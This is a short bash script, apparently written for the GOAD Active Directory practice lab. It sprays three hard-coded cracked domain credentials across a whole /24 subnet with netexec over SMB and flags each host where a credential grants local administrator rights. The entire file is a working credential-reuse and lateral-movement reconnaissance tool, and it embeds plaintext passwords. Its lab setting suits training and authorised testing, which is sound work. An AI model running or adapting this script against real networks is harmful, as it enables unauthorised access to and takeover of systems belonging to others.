#!/usr/bin/env bash
# Probe remote-exec rights on every GOAD host with every cracked credential.
# Reports Pwn3d (local admin) or just Plain authentication (no shell).

set -u

CREDS=(
  "north.sevenkingdoms.local:brandon.stark:iseedeadpeople"
  "north.sevenkingdoms.local:jon.snow:iknownothing"
  "essos.local:missandei:fr3edom"
)

for cred in "${CREDS[@]}"; do
  d=${cred%%:*}; rest=${cred#*:}
  u=${rest%%:*}; p=${rest#*:}
  echo
  echo "==================  $u @ $d  =================="
  nxc smb 192.168.56.0/24 -u "$u" -p "$p" -d "$d" 2>&1 \
    | grep -E "SMB.*445" \
    | awk '{ for (i=1;i<=NF;i++) if ($i ~ /Pwn3d/) tag="LOCAL-ADMIN"; print $1, $2, $3, $4, $5, (tag ? "<<< "tag" >>>" : "(auth ok, no admin)") ; tag="" }'
done
